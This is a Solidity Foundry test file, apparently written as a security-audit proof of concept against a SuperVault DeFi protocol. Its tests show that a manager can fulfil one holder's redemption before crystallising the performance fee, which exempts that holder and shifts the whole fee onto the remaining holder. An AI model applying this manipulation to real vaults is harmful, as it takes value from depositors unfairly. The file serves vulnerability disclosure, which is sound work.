// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.30;

import { Test } from "forge-std/Test.sol";
import { MessageHashUtils } from "@openzeppelin/contracts/utils/cryptography/MessageHashUtils.sol";

import { SuperGovernor } from "../../src/SuperGovernor.sol";
import { SuperVaultAggregator } from "../../src/SuperVault/SuperVaultAggregator.sol";
import { SuperVault } from "../../src/SuperVault/SuperVault.sol";
import { SuperVaultStrategy } from "../../src/SuperVault/SuperVaultStrategy.sol";
import { SuperVaultEscrow } from "../../src/SuperVault/SuperVaultEscrow.sol";
import { ECDSAPPSOracle } from "../../src/oracles/ECDSAPPSOracle.sol";
import { ISuperVaultAggregator } from "../../src/interfaces/SuperVault/ISuperVaultAggregator.sol";
import { ISuperVaultStrategy } from "../../src/interfaces/SuperVault/ISuperVaultStrategy.sol";
import { IECDSAPPSOracle } from "../../src/interfaces/oracles/IECDSAPPSOracle.sol";
import { MockERC20 } from "../mocks/MockERC20.sol";

/// @notice Two economically identical users receive different fee treatment solely
/// because one redemption is fulfilled before performance-fee crystallisation.
contract SelectivePreSkimExitFeeShiftPoC is Test {
    using MessageHashUtils for bytes32;

    uint256 internal constant VALIDATOR_1_KEY = 0xA11CE;
    uint256 internal constant VALIDATOR_2_KEY = 0xB0B;

    SuperGovernor internal governor;
    SuperVaultAggregator internal aggregator;
    ECDSAPPSOracle internal oracle;
    MockERC20 internal asset;
    SuperVault internal vault;
    SuperVaultStrategy internal strategy;

    address internal manager;
    address internal alice;
    address internal bob;

    function setUp() public {
        manager = makeAddr("manager");
        alice = makeAddr("alice");
        bob = makeAddr("bob");

        governor = new SuperGovernor(
            address(this),
            address(this),
            address(this),
            address(this),
            address(this),
            address(this),
            makeAddr("treasury"),
            false
        );

        address vaultImpl = address(new SuperVault(address(governor)));
        address strategyImpl = address(new SuperVaultStrategy(address(governor)));
        address escrowImpl = address(new SuperVaultEscrow());

        aggregator = new SuperVaultAggregator(address(governor), vaultImpl, strategyImpl, escrowImpl);
        governor.setAddress(governor.SUPER_VAULT_AGGREGATOR(), address(aggregator));

        asset = new MockERC20("Asset", "ASSET", 18);

        (address vaultAddress, address strategyAddress,) = aggregator.createVault(
            ISuperVaultAggregator.VaultCreationParams({
                asset: address(asset),
                name: "Selective Fee Vault",
                symbol: "SFV",
                mainManager: manager,
                secondaryManagers: new address[](0),
                minUpdateInterval: 5,
                maxStaleness: 300,
                feeConfig: ISuperVaultStrategy.FeeConfig({
                    performanceFeeBps: 1_000,
                    managementFeeBps: 0,
                    recipient: manager
                })
            })
        );

        vault = SuperVault(vaultAddress);
        strategy = SuperVaultStrategy(payable(strategyAddress));

        vm.prank(manager);
        aggregator.updateDeviationThreshold(address(strategy), 1e18);

        oracle = new ECDSAPPSOracle(address(governor), "SuperformOraclePPS", "1");

        address[] memory validators = new address[](2);
        validators[0] = vm.addr(VALIDATOR_1_KEY);
        validators[1] = vm.addr(VALIDATOR_2_KEY);
        bytes[] memory publicKeys = new bytes[](2);

        governor.setValidatorConfig(1, validators, publicKeys, 2, "");
        governor.proposeActivePPSOracle(address(oracle));
        vm.warp(block.timestamp + 7 days);
        governor.executeActivePPSOracleChange();
        _updatePPS(1 ether);

        asset.mint(alice, 50 ether);
        asset.mint(bob, 50 ether);

        vm.startPrank(alice);
        asset.approve(address(vault), type(uint256).max);
        vault.deposit(50 ether, alice);
        vm.stopPrank();

        vm.startPrank(bob);
        asset.approve(address(vault), type(uint256).max);
        vault.deposit(50 ether, bob);
        vm.stopPrank();

        // Both users held equal shares throughout the same 100-asset gain.
        asset.mint(address(strategy), 100 ether);
        _updatePPS(2 ether);

        assertEq(vault.balanceOf(alice), 50 ether);
        assertEq(vault.balanceOf(bob), 50 ether);
        assertEq(vault.convertToAssets(50 ether), 100 ether);
    }

    function test_Control_SkimFirstTreatsEqualUsersEqually() public {
        vm.prank(manager);
        strategy.skimPerformanceFee();

        assertEq(aggregator.getPPS(address(strategy)), 1.9 ether);
        assertEq(vault.convertToAssets(vault.balanceOf(alice)), 95 ether);
        assertEq(vault.convertToAssets(vault.balanceOf(bob)), 95 ether);
    }

    function test_PoC_ManagerCanExemptAliceAndLeaveBobAsOnlyRemainingFeeBase() public {
        vm.prank(alice);
        vault.requestRedeem(50 ether, alice, alice);

        address[] memory controllers = new address[](1);
        controllers[0] = alice;
        uint256[] memory outputs = new uint256[](1);
        outputs[0] = 100 ether;

        vm.prank(manager);
        strategy.fulfillRedeemRequests(controllers, outputs);

        // Alice exits before fee crystallisation at the full gross value.
        vm.prank(alice);
        vault.withdraw(100 ether, alice, alice);
        assertEq(asset.balanceOf(alice), 100 ether);

        uint256 strategyBefore = asset.balanceOf(address(strategy));
        vm.prank(manager);
        strategy.skimPerformanceFee();
        uint256 feeCollected = strategyBefore - asset.balanceOf(address(strategy));

        // Only Bob's remaining 50 shares are used in the fee formula.
        assertEq(feeCollected, 5 ether);
        assertEq(aggregator.getPPS(address(strategy)), 1.9 ether);
        assertEq(vault.convertToAssets(vault.balanceOf(bob)), 95 ether);

        // Equal holders exposed to the same gain end with different net outcomes solely
        // because Alice was fulfilled before skim and Bob remained during skim.
        assertEq(asset.balanceOf(alice), 100 ether);
        assertEq(vault.convertToAssets(vault.balanceOf(bob)), 95 ether);
    }

    function test_PoC_TotalFeeDependsOnlyOnCallOrdering() public {
        uint256 feeIfSkimmedFirst = 10 ether;

        vm.prank(alice);
        vault.requestRedeem(50 ether, alice, alice);

        address[] memory controllers = new address[](1);
        controllers[0] = alice;
        uint256[] memory outputs = new uint256[](1);
        outputs[0] = 100 ether;

        vm.prank(manager);
        strategy.fulfillRedeemRequests(controllers, outputs);

        uint256 strategyBefore = asset.balanceOf(address(strategy));
        vm.prank(manager);
        strategy.skimPerformanceFee();
        uint256 feeIfRedeemedFirst = strategyBefore - asset.balanceOf(address(strategy));

        assertEq(feeIfRedeemedFirst, 5 ether);
        assertEq(feeIfSkimmedFirst - feeIfRedeemedFirst, 5 ether);
    }

    function _updatePPS(uint256 newPPS) internal {
        vm.warp(block.timestamp + 10);
        uint256 timestamp = block.timestamp;
        bytes[] memory proofs = _createProofs(address(strategy), newPPS, timestamp);
        oracle.updatePPS(_singleUpdateArgs(address(strategy), newPPS, timestamp, proofs));
        assertEq(aggregator.getPPS(address(strategy)), newPPS);
    }

    function _createProofs(
        address strategy_,
        uint256 pps,
        uint256 timestamp
    ) internal returns (bytes[] memory proofs) {
        bytes32 structHash = keccak256(
            abi.encodePacked(
                oracle.UPDATE_PPS_TYPEHASH(),
                strategy_,
                pps,
                timestamp,
                oracle.noncePerStrategy(strategy_)
            )
        );
        bytes32 digest = oracle.domainSeparator().toTypedDataHash(structHash);

        uint256 firstKey = VALIDATOR_1_KEY;
        uint256 secondKey = VALIDATOR_2_KEY;
        if (vm.addr(firstKey) > vm.addr(secondKey)) {
            (firstKey, secondKey) = (secondKey, firstKey);
        }

        proofs = new bytes[](2);
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(firstKey, digest);
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(secondKey, digest);
        proofs[0] = abi.encodePacked(r1, s1, v1);
        proofs[1] = abi.encodePacked(r2, s2, v2);
    }

    function _singleUpdateArgs(
        address strategy_,
        uint256 pps,
        uint256 timestamp,
        bytes[] memory proofs
    ) internal pure returns (IECDSAPPSOracle.UpdatePPSArgs memory args) {
        address[] memory strategies = new address[](1);
        strategies[0] = strategy_;

        bytes[][] memory proofsArray = new bytes[][](1);
        proofsArray[0] = proofs;

        uint256[] memory ppss = new uint256[](1);
        ppss[0] = pps;

        uint256[] memory timestamps = new uint256[](1);
        timestamps[0] = timestamp;

        args = IECDSAPPSOracle.UpdatePPSArgs({
            strategies: strategies,
            proofsArray: proofsArray,
            ppss: ppss,
            timestamps: timestamps
        });
    }
}
